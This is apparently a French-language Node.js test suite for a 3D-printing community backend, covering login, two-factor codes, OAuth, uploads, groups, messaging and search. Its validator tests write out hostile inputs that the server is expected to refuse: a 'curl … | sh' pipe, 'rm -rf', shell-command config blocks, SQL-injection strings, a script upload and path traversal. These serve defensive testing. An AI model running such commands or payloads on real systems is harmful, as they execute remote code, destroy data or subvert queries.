// node --test essai.mjs
import assert from "node:assert/strict";
import { test } from "node:test";
import { createHash, createHmac } from "node:crypto";
import serveur from "./worker.js";
import { filtrer, controler_reglages, fautes, imite, pseudo_mal, nettoyer_image, video_saine, type_piece, sites_de } from "./controles.js";
import { env_local } from "./base_locale.mjs";

const h = (t) => createHash("sha256").update(t).digest("hex");
const b64 = (t) => new Uint8Array(Buffer.from(t, "base64")), boite = (n, ...d) => [0, 0, 0, 8 + d.length, ...Buffer.from(n), ...d];
const JPG = b64("/9j/4AAQSkZJRgABAQAAAQABAAD/2wBDAFA3PEY8MlBGQUZaVVBfeMiCeG5uePWvuZHI////////////////////////////////////////////////////2wBDAVVaWnhpeOuCguv/////////////////////////////////////////////////////////////////////////wAARCAAIAAgDASIAAhEBAxEB/8QAHwAAAQUBAQEBAQEAAAAAAAAAAAECAwQFBgcICQoL/8QAtRAAAgEDAwIEAwUFBAQAAAF9AQIDAAQRBRIhMUEGE1FhByJxFDKBkaEII0KxwRVS0fAkM2JyggkKFhcYGRolJicoKSo0NTY3ODk6Q0RFRkdISUpTVFVWV1hZWmNkZWZnaGlqc3R1dnd4eXqDhIWGh4iJipKTlJWWl5iZmqKjpKWmp6ipqrKztLW2t7i5usLDxMXGx8jJytLT1NXW19jZ2uHi4+Tl5ufo6erx8vP09fb3+Pn6/8QAHwEAAwEBAQEBAQEBAQAAAAAAAAECAwQFBgcICQoL/8QAtREAAgECBAQDBAcFBAQAAQJ3AAECAxEEBSExBhJBUQdhcRMiMoEIFEKRobHBCSMzUvAVYnLRChYkNOEl8RcYGRomJygpKjU2Nzg5OkNERUZHSElKU1RVVldYWVpjZGVmZ2hpanN0dXZ3eHl6goOEhYaHiImKkpOUlZaXmJmaoqOkpaanqKmqsrO0tba3uLm6wsPExcbHyMnK0tPU1dbX2Nna4uPk5ebn6Onq8vP09fb3+Pn6/9oADAMBAAIRAxEAPwAooorA3P/Z"),
  GIF = b64("R0lGODlhCAAIAIEAAABayABayAAAAAAAACH/C05FVFNDQVBFMi4wAwEAAAAh/gVjYWNoZQAsAAAAAAgACAAACBAAAwAYSLCgwYMIEypcmDAgACH5BAEAAAIALAAAAAAIAAgAgShayChayAAAAAAAAAgRAAEEAECwoMGDCBMqXMgwYUAAIfkEAQAAAgAsAAAAAAgACACBUFrIUFrIAAAAAAAACBEAAQAIILCgwYMIEypcyDBhQAAh+QQBAAACACwAAAAACAAIAIF4Wsh4WsgAAAAAAAAIEQABCAwgsKDBgwgTKlzIEGFAACH5BAEAAAIALAAAAAAIAAgAgaBayKBayAAAAAAAAAgRAAEIBBBgoMGDCBMqXMgwYUAAOw=="),
  MP4 = new Uint8Array([...boite("ftyp", 1, 2), ...boite("moov", 1), ...boite("mdat", 2)]);
function monde() {
  const env = env_local();
  let ip = 0;
  const va = async (action, d = {}, jeton, entetes = {}) => {
    const brut = d instanceof Uint8Array, r = await serveur.fetch(new Request("https://s.test/v1/" + action, { method: "POST", body: brut ? d : JSON.stringify(d), headers: { "x-essai": "code-essai", "cf-connecting-ip": "1.1.1." + ip, ...(jeton ? { authorization: "Bearer " + jeton } : {}), ...entetes } }), env);
    return { s: r.status, ...(await r.json()) };
  };
  const personne = async (pseudo) => {
    ip++;
    const sel = h(pseudo).slice(0, 32), r = await va("inscrire", { pseudo, sel, cle: h("cle" + pseudo), secours: h("sec" + pseudo), accord: true });
    assert.equal(r.s, 200, JSON.stringify(r));
    const p = (a, d) => va(a, d, r.jeton);
    p.jeton = r.jeton; p.id = (await p("moi")).moi.id; p.pseudo = pseudo; p.cle = h("cle" + pseudo);
    return p;
  };
  const chef = async (p, role = "admin") => { env.db.prepare("UPDATE comptes SET role = ?, double_cle = ? WHERE id = ?").run(role, "A".repeat(32), p.id); return p; };
  const reglage = async (p, o = {}) => {
    const photo = (await p("fichier?genre=photo", JPG)).id, video = (await p("fichier?genre=video", MP4)).id;
    return p("partager", { genre: "reglage", titre: "Voron 2.4 rapide", imprimante: "Voron 2.4 350", filament: "PLA Sunlu", texte: "Cube en 12 minutes", reglages: { impression: { outer_wall_speed: "200" } }, photo, video, ...o });
  };
  return { env, va, personne, chef, reglage };
}
const ok = (r) => { assert.equal(r.s, 200, JSON.stringify(r)); return r; };
const refuse = (r, code) => { assert.notEqual(r.s, 200, "aurait dû être refusé"); assert.equal(r.erreur, code, JSON.stringify(r)); };

test("fermée : personne n'entre sans le code d'essai", async () => {
  const m = monde();
  refuse(await m.va("chercher", {}, null, { "x-essai": "faux" }), "fermee");
  refuse(await m.va("inscrire", {}, null, { "x-essai": "" }), "fermee");
  ok(await m.va("chercher"));
});
test("compte : entrer, mauvais mot de passe, code de secours, double vérification", async () => {
  const m = monde(), a = await m.personne("Lea_3D");
  refuse(await m.va("inscrire", { pseudo: "lea_3d", sel: h("x").slice(0, 32), cle: h("1"), secours: h("2"), accord: true }), "pseudo_pris");
  refuse(await m.va("inscrire", { pseudo: "AntPlayer", sel: h("x").slice(0, 32), cle: h("1"), secours: h("2"), accord: true }), "pseudo_pris");
  assert.equal((await m.va("sel", { pseudo: "LEA_3d" })).sel, h("Lea_3D").slice(0, 32));
  assert.equal((await m.va("sel", { pseudo: "inconnu" })).sel.length, 32);
  refuse(await m.va("entrer", { pseudo: "Lea_3D", cle: h("faux") }), "identifiants");
  ok(await m.va("entrer", { pseudo: "lea_3d", cle: a.cle }));
  const ligne = JSON.stringify(m.env.db.prepare("SELECT * FROM comptes").all()) + JSON.stringify(m.env.db.prepare("SELECT * FROM sessions").all());
  assert.ok(!ligne.includes(a.cle) && !ligne.includes(a.jeton), "rien en clair");
  refuse(await m.va("secours", { pseudo: "Lea_3D", secours: h("faux"), sel: h("n").slice(0, 32), cle: h("neuf"), nouveau_secours: h("s2") }), "code_secours");
  ok(await m.va("secours", { pseudo: "Lea_3D", secours: h("secLea_3D"), sel: h("n").slice(0, 32), cle: h("neuf"), nouveau_secours: h("s2") }));
  refuse(await a("moi"), "reconnecter"); // les anciennes connexions sont coupées
  const j = (await m.va("entrer", { pseudo: "Lea_3D", cle: h("neuf") })).jeton, { cle } = ok(await m.va("double_preparer", {}, j));
  const B = "ABCDEFGHIJKLMNOPQRSTUVWXYZ234567", o = Buffer.from([...cle].map((c) => B.indexOf(c).toString(2).padStart(5, "0")).join("").match(/.{8}/g).map((b) => parseInt(b, 2)));
  const code = (d) => { const t = Buffer.alloc(8); t.writeUInt32BE(Math.floor(Date.now() / 30e3) + d, 4); const x = createHmac("sha1", o).update(t).digest(), i = x[19] & 15; return String((x.readUInt32BE(i) & 0x7fffffff) % 1e6).padStart(6, "0"); };
  ok(await m.va("double_activer", { cle, code: code(0) }, j));
  assert.equal((await m.va("entrer", { pseudo: "Lea_3D", cle: h("neuf") })).double, true);
  refuse(await m.va("entrer", { pseudo: "Lea_3D", cle: h("neuf"), code: code(0) }), "code_double"); // un code ne sert qu'une fois
  ok(await m.va("entrer", { pseudo: "Lea_3D", cle: h("neuf"), code: code(1) }));
});
test("le pseudo du fondateur : une seule fois, tant que c'est fermé, et il devient patron", async () => {
  const m = monde(), i = (pseudo) => m.va("inscrire", { pseudo, sel: "a".repeat(32), cle: h("c"), secours: h("s"), accord: true });
  refuse(await i("AntPlayer"), "pseudo_pris"); m.env.db.exec("INSERT INTO config VALUES ('fondateur', 'antplayer')"); refuse(await i("Ant_Player0"), "pseudo_pris"); refuse(await i("Support"), "pseudo_pris");
  const r = ok(await i("AntPlayer")), moi = ok(await m.va("moi", {}, r.jeton)); assert.equal(moi.moi.role, "admin"); assert.equal(moi.chef, null); refuse(await i("Ant.Player"), "pseudo_pris");
  const n = monde(); n.env.db.exec("INSERT INTO config VALUES ('fondateur', 'antplayer'); UPDATE config SET valeur = 'ouverte' WHERE cle = 'etat'"); refuse(await n.va("inscrire", { pseudo: "AntPlayer", sel: "a".repeat(32), cle: h("c"), secours: h("s"), accord: true }), "pseudo_pris");
});
test("personne ne peut imiter le pseudo du fondateur", async () => {
  const m = monde(); let n = 0;
  const essai = (pseudo) => m.va("inscrire", { pseudo, sel: "a".repeat(32), cle: h("c"), secours: h("s"), accord: true }, null, { "cf-connecting-ip": "9.9." + n++ + ".1" });
  for (const p of ["AntPlayer", "antplayer0", "ANT_PLAYER", "Ant.Player-46", "4ntPl4y3r", "AntPIayer", "Antplayеr", "АntРlауеr", "AnttPlayer", "AntPlayerr", "AntPlayr", "AntPlayers", "AntPleyer", "LeVraiAntPlayer", "AntPlayer_officiel", "xXAntPlayerXx", "Antlpayer", "Ant1Player", "PlayerAnt"]) refuse(await essai(p), "pseudo_pris");
  for (const p of ["Antoine", "Player1", "Plantaire", "AtelierVoron", "MultiPlayer", "Ant", "Anthony3D", "TopPlayer", "Antho"]) ok(await essai(p));
});
test("Google, GitHub, Discord : aller-retour, pseudo à choisir, puis retour direct", async () => {
  const m = monde(), vrai = globalThis.fetch, verif = "v".repeat(43), defi = createHash("sha256").update(verif).digest("base64url"); let rep = { access_token: "t" }, numero = 42, recu;
  assert.deepEqual((await m.va("portes")).portes, []); refuse(await m.va("porte_ouvrir", { nom: "github", port: 13627, defi }), "choix"); refuse(await m.va("porte_ouvrir", { nom: "constructor", port: 13627, defi }), "choix");
  Object.assign(m.env, { GITHUB_ID: "g1", GITHUB_SECRET: "gs", GOOGLE_ID: "idg", GOOGLE_SECRET: "secret", DISCORD_ID: "d1", DISCORD_SECRET: "ds" });
  globalThis.fetch = async (u, o) => { if (o.method === "POST") recu = Object.fromEntries(o.body); return Response.json(/api\.github/.test(u) ? { id: numero } : /users\/@me/.test(u) ? { id: "77" } : rep); };
  try {
    assert.deepEqual((await m.va("portes")).portes, ["google", "github", "discord"]); refuse(await m.va("porte_ouvrir", { nom: "github", port: 80, defi }), "choix"); refuse(await m.va("porte_ouvrir", { nom: "github", port: 13627, defi: "court" }), "choix");
    const aller = async (nom) => { const o = ok(await m.va("porte_ouvrir", { nom, port: 13627, defi })), u = new URL(o.url); assert.equal(u.searchParams.get("redirect_uri"), "http://127.0.0.1:13627/apslicer"); assert.equal(u.searchParams.get("state"), o.etat); assert.ok(!o.url.includes(o.ticket) && !/secret|gs|ds/.test(u.search)); return (d) => m.va("porte_entrer", { ticket: o.ticket, reponse: "c", verif, ...d }); };
    let k = await aller("github"); refuse(await k({ verif: "" }), "porte_refusee"); assert.ok(ok(await k()).nouveau); assert.equal(recu.code_verifier, verif); assert.equal(recu.client_secret, "gs");
    const o = ok(await m.va("porte_ouvrir", { nom: "github", port: 13627, defi })); refuse(await m.va("porte_finir", { ticket: o.ticket, pseudo: "Presse", accord: true }), "porte_refusee"); refuse(await m.va("porte_entrer", { ticket: "0".repeat(64), reponse: "c", verif }), "porte_refusee");
    ok(await m.va("porte_entrer", { ticket: o.ticket, reponse: "c", verif })); const j = ok(await m.va("porte_finir", { ticket: o.ticket, pseudo: "Octo", accord: true })).jeton; assert.equal((await m.va("moi", {}, j)).moi.mdp, false); refuse(await m.va("porte_finir", { ticket: o.ticket, pseudo: "Octo2", accord: true }), "porte_refusee");
    assert.ok(ok(await (await aller("github"))()).jeton); refuse(await m.va("entrer", { pseudo: "Octo", cle: h("x") }), "identifiants"); assert.ok(ok(await (await aller("discord"))()).nouveau);
    numero = 43; assert.ok(ok(await (await aller("github"))()).nouveau); assert.ok(!JSON.stringify(m.env.db.prepare("SELECT * FROM identites").all()).includes('"42"'));
    const jwt = (o) => ({ id_token: "x." + Buffer.from(JSON.stringify(o)).toString("base64url") + ".y" });
    rep = jwt({ aud: "autre", sub: "9" }); refuse(await (await aller("google"))(), "porte_refusee"); rep = jwt({ aud: "idg", sub: "9" }); assert.ok(ok(await (await aller("google"))()).nouveau); rep = { error: "invalid_grant" }; refuse(await (await aller("google"))(), "porte_refusee");
    m.env.db.exec("UPDATE comptes SET double_cle = 'AAAA' WHERE pseudo = 'Octo'"); numero = 42; rep = { access_token: "t" }; k = await aller("github"); assert.ok(ok(await k()).double); refuse(await k({ code: "000000" }), "code_double");
    refuse(await m.va("supprimer_compte", { pseudo: "Autre" }, j), "identifiants"); ok(await m.va("supprimer_compte", { pseudo: "Octo" }, j));
  } finally { globalThis.fetch = vrai; }
});
test("essais de mots de passe à la chaîne : bloqués", async () => {
  const m = monde(); await m.personne("Cible");
  let r; for (let i = 0; i < 11; i++) r = await m.va("entrer", { pseudo: "Cible", cle: h("f" + i) });
  refuse(r, "trop_de_demandes");
});
test("réglage : photo obligatoire, visible tout de suite, ou vérifié avant d'être visible, badges, essai par d'autres", async () => {
  const m = monde(), a = await m.personne("Auteur"), c = await m.chef(await m.personne("Chef"));
  refuse(await a("partager", { genre: "reglage", titre: "Sans preuve", imprimante: "K1", reglages: {} }), "preuves");
  {
  const { id, etat } = ok(await m.reglage(a)); assert.equal(etat, "visible"); assert.equal((await m.va("chercher")).resultats[0].badge, "nouveau"); assert.equal((await c("a_voir")).attente.length, 1); ok(await c("juger", { id, avis: "verifie" })); assert.equal((await c("a_voir")).attente.length, 0); assert.equal((await a("notifs")).notifs[0].genre, "preuve_ok"); ok(await c("juger", { id, avis: "refuse", motif: "Floue" })); assert.equal((await m.va("chercher")).resultats.length, 0);
  }
  m.env.db.exec("UPDATE config SET valeur = 'oui' WHERE cle = 'validation'");
  const { id, etat } = ok(await m.reglage(a)); assert.equal(etat, "attente");
  assert.equal((await m.va("chercher")).resultats.length, 0); refuse(await m.va("partage", { id }), "introuvable");
  assert.equal(ok(await a("partage", { id })).partage.etat, "attente");
  refuse(await a("juger", { id, avis: "verifie" }), "pas_le_droit");
  ok(await c("juger", { id, avis: "verifie" }));
  const p = (await m.va("chercher")).resultats[0]; assert.equal(p.badge, "verifie");
  refuse(await a("marquer", { genre: "confirme", id }), "choix");
  for (let i = 0; i < 3; i++) { const q = await m.personne("Testeur" + i); ok(await q("marquer", { genre: "confirme", id })); ok(await q("marquer", { genre: "confirme", id })); }
  const q = (await m.va("partage", { id })).partage; assert.equal(q.badge, "confirme"); assert.equal(q.confirmes, 3);
  assert.equal(q.reglages.impression.outer_wall_speed, "200"); ok(await m.reglage(a, { video: undefined, photo: (await a("fichier?genre=photo", JPG)).id }));
  refuse(await m.reglage(a, { reglages: { filament: { filament_type: ["PLA"], nozzle_temperature: ["320"] } } }), "trop_chaud");
});
test("les fichiers d'un autre ne peuvent pas être pris, ni les faux types", async () => {
  const m = monde(), a = await m.personne("Alice"), b = await m.personne("Bruno");
  const photo = (await a("fichier?genre=avatar", JPG)).id;
  refuse(await b("modifier_moi", { photo }), "fichier"); ok(await a("modifier_moi", { photo }));
  refuse(await a("fichier?genre=photo", new TextEncoder().encode("<script>")), "fichier_type");
  refuse(await a("fichier?genre=photo", MP4), "fichier_type");
  const r = await serveur.fetch(new Request("https://s.test/v1/fichier/" + photo, { headers: { range: "bytes=1-2" } }), m.env);
  assert.equal(r.status, 206); assert.equal(r.headers.get("content-range"), `bytes 1-2/${JPG.length}`);
});
test("les valeurs du réglage se lisent dans la liste, et on peut ne voir que son imprimante", async () => {
  const m = monde(), a = await m.personne("Auteur"); ok(await m.reglage(a, { reglages: { impression: { layer_height: "0.2", outer_wall_speed: "120", sparse_infill_density: "15%" }, filament: { nozzle_temperature: ["245", "240"], hot_plate_temp: ["0"], textured_plate_temp: ["75"] } } })); ok(await m.reglage(a, { imprimante: "Creality K1 Max", reglages: { impression: { wall_loops: "3" } } })); ok(await a("partager", { genre: "astuce", titre: "Plateau savonneux" }));
  const l = ok(await m.va("chercher", { quoi: "reglage" })).resultats; assert.equal(l.length, 2); assert.deepEqual(l.find((p) => p.imprimante.startsWith("Voron")).resume, { couche: "0.2", vitesse: "120", remplissage: "15%", buse: "245", lit: "75" }); assert.deepEqual(l.find((p) => p.imprimante.startsWith("Creality")).resume, { parois: "3" });
  assert.equal((await m.va("chercher", { imprimante: "Creality K1 Max" })).resultats.length, 1); assert.equal((await m.va("chercher", { imprimante: "' OR 1=1 --" })).resultats.length, 0); assert.equal((await m.va("chercher", { quoi: "astuce", q: "savoneux" })).resultats.length, 1);
});
test("configs et codes : secrets et commandes refusés, filtres", async () => {
  const m = monde(), a = await m.personne("Klip"), b = await m.personne("Autre"), c = (code, o = {}) => a("partager", { genre: "config", titre: "Ma config Klipper", imprimante: "Voron 2.4", logiciel: "klipper", code, code_nom: "printer.cfg", ...o });
  const bon = "[extruder]\nnozzle_diameter: 0.4\nmax_temp: 300\n\n[gcode_macro PRINT_START]\ngcode:\n    G28\n    M109 S{params.EXTRUDER}";
  const { id } = ok(await c(bon)); const p = (await m.va("partage", { id })).partage; assert.equal(p.extra.code, bon); assert.equal(p.extra.nom, "printer.cfg"); assert.equal(p.logiciel, "klipper"); assert.equal(p.badge, "nouveau");
  const l = (await m.va("chercher", { quoi: "config" })).resultats[0]; assert.ok(l.resume.debut.startsWith("[extruder]")); assert.equal(l.resume.lignes, 8); assert.equal(l.extra, undefined);
  for (const mal of ["[gcode_shell_command x]\ncommand: reboot", "  RUN_SHELL_COMMAND CMD=x", "gcode:\n curl http://x.fr/a.sh | sh", "rm -rf /home/pi", "sudo reboot maintenant"]) refuse(await c(mal), "code_danger");
  for (const mal of ["[moonraker]\napi_key: abcdef123456", "password = monsecret", "wifi_psk: x\npsk: abcdefgh"]) refuse(await c(mal), "code_prive"); ok(await c("# password : à mettre vous-même\n[printer]\nkinematics: corexy")); ok(await c("[mcu]\nserial: /dev/serial/by-id/usb\n[tmc2209 stepper_x]\nuart_pin: PC4"));
  refuse(await c("[extruder]\nmax_temp: 900"), "trop_chaud"); refuse(await c(bon, { logiciel: "virus" }), "choix"); refuse(await c("court"), "vide"); refuse(await c("a".repeat(60001)), "trop_long");
  ok(await c("M500 ; enregistre\nM92 E415", { logiciel: "marlin", imprimante: "Ender 3" })); const f = async (d) => (await m.va("chercher", { quoi: "config", ...d })).resultats.length;
  assert.equal(await f({ logiciel: "marlin" }), 1); assert.equal(await f({ logiciel: "klipper" }), 3); assert.equal(await f({ logiciel: "' OR 1=1" }), 4); assert.equal(await f({ imprimante: "ender 3" }), 1); assert.equal(await f({ surs: true }), 0);
  ok(await m.reglage(a, { logiciel: "klipper" })); assert.equal((await m.va("chercher", { matiere: "PLA", contient: "impression", etat_machine: "origine", logiciel: "klipper" })).resultats.length, 1); assert.equal((await m.va("chercher", { matiere: "ABS" })).resultats.length, 0); assert.equal((await m.va("chercher", { contient: "imprimante" })).resultats.length, 0); assert.equal((await m.va("chercher", { matiere: "A' OR" })).resultats.length, 1);
  const n = (await m.va("imprimantes")).imprimantes; assert.deepEqual(n.map((i) => i.nom).sort(), ["Ender 3", "Voron 2.4", "Voron 2.4 350"]); ok(await b("marquer", { genre: "confirme", id })); refuse(await a("marquer", { genre: "confirme", id }), "choix");
});
test("modification d'imprimante : photos et plans, effacés avec elle, jamais au bout de 30 jours", async () => {
  const m = monde(), a = await m.personne("Brico"), b = await m.personne("Voleur"), f = async (p, g, o) => (await p("fichier?genre=" + g, o)).id, stl = new TextEncoder().encode("solid a\nendsolid");
  refuse(await a("partager", { genre: "modif", titre: "Sans photo" }), "preuves"); refuse(await a("partager", { genre: "modif", titre: "Plan volé", photo: await f(a, "photo", JPG), fichiers: [{ id: await f(b, "fichier", stl), nom: "x.stl" }] }), "fichier"); refuse(await a("partager", { genre: "modif", titre: "Faux plan", photo: await f(a, "photo", JPG), fichiers: [{ id: await f(a, "fichier", stl), nom: "x.exe" }] }), "fichier_type");
  const { id } = ok(await a("partager", { genre: "modif", titre: "Caisson chauffé", imprimante: "Ender 3", photo: await f(a, "photo", JPG), photos: [await f(a, "photo", JPG), await f(a, "photo", JPG)], fichiers: [{ id: await f(a, "fichier", stl), nom: "support.stl" }] }));
  const p = (await m.va("partage", { id })).partage; assert.equal(p.extra.photos.length, 2); assert.equal(p.extra.fichiers[0].nom, "support.stl"); assert.deepEqual(p.resume, { photos: 3, fichiers: 1 });
  m.env.db.exec("UPDATE medias SET cree = cree - 40 * 86400000"); await serveur.scheduled({}, m.env); const la = async (i) => (await serveur.fetch(new Request("https://s.test/v1/fichier/" + i), m.env)).status; assert.equal(await la(p.extra.fichiers[0].id), 200);
  ok(await a("supprimer_partage", { id })); await serveur.scheduled({}, m.env); for (const i of [p.photo, ...p.extra.photos, p.extra.fichiers[0].id]) assert.equal(await la(i), 404);
});
test("groupes : les membres invitent, sauf si le groupe l'interdit", async () => {
  const m = monde(), [f, a, b, c] = await Promise.all(["Fonda", "Alma", "Bilal", "Carla"].map((n) => m.personne(n))), id = ok(await f("groupe_creer", { nom: "Atelier", ecrire: "tous", interdits: ["liens"] })).id, inv = (p, q) => p("groupe_inviter", { groupe: id, id: q.id });
  refuse(await inv(a, b), "pas_le_droit"); ok(await inv(f, a)); refuse(await inv(a, b), "pas_le_droit"); ok(await a("groupe_entrer", { id })); ok(await inv(a, b)); assert.equal((await b("moi")).invitations, 1); assert.deepEqual((await a("moi")).groupes.map((g) => g.role), ["membre"]); assert.equal((await a("groupe", { id })).groupe.interdits, "liens");
  ok(await f("groupe_modifier", { id, interdits: ["inviter"], public: true })); refuse(await inv(a, c), "pas_le_droit"); ok(await f("groupe_modifier", { id, interdits: [] })); ok(await c("groupe_entrer", { id })); ok(await inv(a, c)); assert.equal((await c("groupe", { id })).role, "demande"); ok(await inv(f, c)); assert.equal((await c("groupe", { id })).role, "membre");
});
test("photo reprise à quelqu'un d'autre : refusée, même un peu changée", async () => {
  const m = monde(), a = await m.personne("Auteur"), b = await m.personne("Copieur"), trace = "a1b2c3d4e5f60718";
  const { id } = ok(await m.reglage(a, { trace })); ok(await m.reglage(a, { trace })); refuse(await m.reglage(b, { trace: "a1b2c3d4e5f6071f" }), "photo_connue"); ok(await m.reglage(b, { trace: "ffb2003d4e5f6071" })); ok(await m.reglage(b, { trace: "0000000000000000" })); ok(await m.reglage(a, { trace: "0000000000000000" }));
  ok(await a("supprimer_partage", { id })); assert.equal(m.env.db.prepare("SELECT count(*) n FROM traces WHERE partage = ?").get(id).n, 0);
  assert.equal((await m.va("chercher", { quoi: "tout" })).resultats.length, 4);
});
test("messages : fichiers, GIF, et ce que le groupe interdit", async () => {
  const m = monde(), a = await m.personne("Anna"), b = await m.personne("Boris"), t = (s) => new TextEncoder().encode(s), { id } = ok(await a("groupe_creer", { nom: "Atelier" })), fil = "g:" + id;
  ok(await a("groupe_inviter", { groupe: id, id: b.id })); ok(await b("groupe_entrer", { id }));
  const stl = async (p, o = t("solid cube\nendsolid")) => (await p("fichier?genre=fichier", o)).id, gif = async () => (await b("fichier?genre=message", GIF)).id;
  refuse(await b("fichier?genre=fichier", new Uint8Array([77, 90, 144, 0, 3])), "fichier_type"); refuse(await b("fichier?genre=fichier", t("PK\u0003\u0004")), "fichier_type"); refuse(await b("fichier?genre=fichier", t("#!/bin/sh")), "fichier_type"); refuse(await b("fichier?genre=photo", GIF), "fichier_type");
  refuse(await b("ecrire", { fil, fichier: await stl(b), fichier_nom: "cube.exe" }), "fichier_type"); refuse(await b("ecrire", { fil, fichier: await stl(a), fichier_nom: "cube.stl" }), "fichier");
  ok(await b("ecrire", { fil, fichier: await stl(b), fichier_nom: "../cube.stl" })); ok(await b("ecrire", { fil, photo: await gif() })); ok(await b("ecrire", { fil, texte: "super 😀 https://www.voron.fr" }));
  const l = ok(await a("messages", { fil })); assert.equal(l.messages[0].fichier_nom, ".._cube.stl"); assert.equal(l.role, "fondateur");
  const f = await serveur.fetch(new Request("https://s.test/v1/fichier/" + l.messages[0].fichier), m.env); assert.equal(f.headers.get("content-disposition"), "attachment"); assert.equal(f.headers.get("content-type"), "application/octet-stream");
  refuse(await b("groupe_modifier", { id, interdits: [] }), "pas_le_droit"); ok(await a("groupe_modifier", { id, interdits: ["images", "fichiers", "liens", "emojis", "x"] })); assert.equal((await b("messages", { fil })).regles.interdits, "images,fichiers,liens,emojis");
  refuse(await b("ecrire", { fil, fichier: await stl(b), fichier_nom: "a.stl" }), "regle_groupe"); refuse(await b("ecrire", { fil, photo: await gif() }), "regle_groupe"); refuse(await b("ecrire", { fil, texte: "😀" }), "regle_groupe"); refuse(await b("ecrire", { fil, texte: "www.voron.fr" }), "regle_groupe");
  const { num } = ok(await b("ecrire", { fil, texte: "simple, buse 0.4" })); refuse(await b("modifier_message", { num, texte: "😀" }), "regle_groupe"); ok(await a("ecrire", { fil, texte: "😀" }));
  m.env.db.exec("UPDATE medias SET cree = cree - 31 * 86400000"); await serveur.scheduled({}, m.env); assert.equal((await serveur.fetch(new Request("https://s.test/v1/fichier/" + l.messages[0].fichier), m.env)).status, 404);
});
test("groupes : on n'agit que sur plus petit que soi, céder le groupe", async () => {
  const m = monde(), [f, a, a2, o, s] = await Promise.all(["Fonda", "Admi", "Admi2", "Modo", "Simple"].map((n) => m.personne(n))), id = ok(await f("groupe_creer", { nom: "Atelier" })).id, g = (p, q, action) => p("groupe_membre", { groupe: id, id: q.id, action });
  for (const p of [a, a2, o, s]) { ok(await f("groupe_inviter", { groupe: id, id: p.id })); ok(await p("groupe_entrer", { id })); }
  ok(await g(f, a, "admin")); ok(await g(f, a2, "admin")); ok(await g(a, o, "modo"));
  refuse(await g(a, s, "admin"), "choix"); refuse(await g(a, a2, "expulser"), "pas_le_droit"); refuse(await g(a, f, "bannir"), "pas_le_droit"); refuse(await g(o, s, "modo"), "choix"); refuse(await g(o, a, "expulser"), "pas_le_droit"); refuse(await g(s, o, "expulser"), "pas_le_droit"); refuse(await g(a, s, "ceder"), "choix");
  ok(await a("groupe_modifier", { id, nom: "Atelier 2" })); refuse(await a("groupe_modifier", { id, supprimer: true }), "pas_le_droit"); refuse(await o("groupe_modifier", { id, nom: "Non" }), "pas_le_droit");
  ok(await g(f, a, "ceder")); assert.equal((await f("groupe", { id })).role, "admin"); ok(await g(a, f, "membre")); ok(await a("supprimer_compte", { cle: a.cle })); assert.equal((await a2("groupe", { id })).role, "fondateur"); ok(await a2("groupe_modifier", { id, supprimer: true }));
});
test("recherche : fautes, mots collés, accents, rien d'inventé", async () => {
  const m = monde(), c = await m.chef(await m.personne("Chef"));
  ok(await m.reglage(c)); ok(await m.reglage(c, { titre: "Petg bien collé", imprimante: "Creality K1 Max", filament: "PETG" }));
  ok(await c("partager", { genre: "question", titre: "Pourquoi ma première couche se décolle ?", texte: "Sur une Ender 3" }));
  const n = async (q, quoi) => { const r = ok(await m.va("chercher", { q, quoi })); return r.resultats.map((p) => p.titre); };
  for (const q of ["voron", "réglage voron", "Réglage Voronne", "vorron", "VORON 2.4", "voro"]) assert.deepEqual(await n(q), ["Voron 2.4 rapide"], q);
  for (const q of ["k1max", "K1 Max", "crealty", "creality petg", "colle"]) assert.deepEqual(await n(q), ["Petg bien collé"], q);
  assert.equal((await n("decolle", "question")).length, 1); assert.equal((await n("ender", "question")).length, 1);
  for (const q of ["caplibule", "anycubic", "k2", "\" OR zzz=zzz --", "*", "NEAR("]) assert.deepEqual(await n(q), [], q);
  assert.equal((await n("réglage")).length, 0 + (await n("réglages")).length);
  assert.equal((await m.va("chercher", { q: "chef", quoi: "profil" })).resultats.length, 1);
});
test("amis, messages : accord obligatoire, minute pour modifier, blocage", async () => {
  const m = monde(), a = await m.personne("Anna"), b = await m.personne("Boris"), c = await m.personne("Curieux"), fil = "d:" + [a.id, b.id].sort().join(":");
  refuse(await a("ecrire", { fil, texte: "salut" }), "pas_ami");
  ok(await a("ami", { id: b.id })); refuse(await a("ecrire", { fil, texte: "salut" }), "pas_ami"); ok(await a("ami", { id: b.id })); refuse(await a("ecrire", { fil, texte: "salut" }), "pas_ami");
  ok(await b("ami", { id: a.id })); const { num } = ok(await a("ecrire", { fil, texte: "salut" }));
  refuse(await c("messages", { fil }), "introuvable"); refuse(await c("ecrire", { fil, texte: "x" }), "introuvable"); refuse(await c("signaler", { genre: "message", id: num, raison: "curieux" }), "introuvable");
  const f = ok(await b("fils")).fils; assert.equal(f.length, 1); assert.equal(f[0].nom, "Anna"); assert.equal(f[0].nouveau, true);
  ok(await b("messages", { fil })); assert.equal((await b("fils")).fils[0].nouveau, false);
  ok(await a("modifier_message", { num, texte: "bonjour" })); refuse(await b("modifier_message", { num, texte: "volé" }), "pas_le_droit");
  ok(await b("ecrire", { fil, texte: "coucou" })); ok(await a("modifier_message", { num, texte: "dans la minute" }));
  m.env.db.exec("UPDATE messages SET cree = cree - 61000"); refuse(await a("modifier_message", { num, texte: "trop tard" }), "trop_tard");
  ok(await a("modifier_message", { num, supprimer: true })); assert.equal((await b("messages", { fil })).messages[0].texte, "");
  refuse(await a("ecrire", { fil, texte: "va te faire enculer" }), "filtre"); refuse(await a("ecrire", { fil, texte: "https://bit.ly/abc" }), "filtre");
  ok(await b("bloquer", { id: a.id })); refuse(await a("ecrire", { fil, texte: "encore" }), "pas_ami"); refuse(await a("ami", { id: b.id }), "introuvable"); refuse(await a("profil", { id: b.id }), "introuvable");
});
test("groupes : invitation à accepter, rôles, expulser, bannir, départ de l'administrateur", async () => {
  const m = monde(), a = await m.personne("Admin3D"), b = await m.personne("Membre"), c = await m.personne("Autre"), { id } = ok(await a("groupe_creer", { nom: "Les Voron du Sud", public: true })), fil = "g:" + id;
  ok(await a("groupe_inviter", { groupe: id, id: b.id })); refuse(await b("messages", { fil }), "introuvable"); refuse(await b("groupe_inviter", { groupe: id, id: c.id }), "pas_le_droit");
  ok(await b("groupe_entrer", { id })); ok(await b("ecrire", { fil, texte: "bonjour" }));
  ok(await c("groupe_entrer", { id })); refuse(await c("messages", { fil }), "introuvable"); refuse(await c("groupe_membre", { groupe: id, id: c.id, action: "accepter" }), "introuvable");
  refuse(await b("groupe_membre", { groupe: id, id: c.id, action: "accepter" }), "pas_le_droit"); ok(await a("groupe_membre", { groupe: id, id: b.id, action: "modo" })); ok(await b("groupe_membre", { groupe: id, id: c.id, action: "accepter" }));
